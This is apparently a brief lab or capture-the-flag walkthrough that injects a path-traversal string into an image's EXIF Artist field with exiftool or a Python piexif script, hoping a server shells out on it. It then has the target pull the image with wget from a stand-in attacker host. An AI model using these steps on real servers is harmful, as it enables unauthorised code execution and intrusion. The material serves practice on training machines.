# Image-Upload RCE via EXIF Metadata Injection

**Platform:** HTB-style box · **Vuln:** app shells out on image EXIF `Artist` field → path injection / RCE

## Goal
Set the EXIF `Artist` tag to a traversal/command string the server trusts,
then get the server to process the crafted image.

## exiftool route
```bash
exiftool -Artist="../tmp/exploit" exploit.jpg
exiftool exploit.jpg | grep Artist     # verify
```
If `exiftool` won't install (`Unable to locate package`), try
`perl-image-exiftool`, or skip to the Python route.

## Python route (`set_artist.py`) — Pillow + piexif
```python
#!/usr/bin/env python3
import piexif
from PIL import Image

img = Image.open('exploit.jpg')
exif_dict = piexif.load(img.info.get('exif', b''))
exif_dict['0th'][piexif.ImageIFD.Artist] = b'../tmp/exploit'
exif_bytes = piexif.dump(exif_dict)
img.save('exploit_modified.jpg', exif=exif_bytes)
print("Artist metadata set")
```
```bash
pip3 install pillow piexif
python3 set_artist.py
```

## Deliver to target
```bash
# attacker
python3 -m http.server 8000
# target
cd /opt/.../static/img/
wget http://ATTACKER-IP:8000/exploit_modified.jpg -O crafted.jpg
```

---

<div align="center">

**Author | Gresa Hisa**

</div>
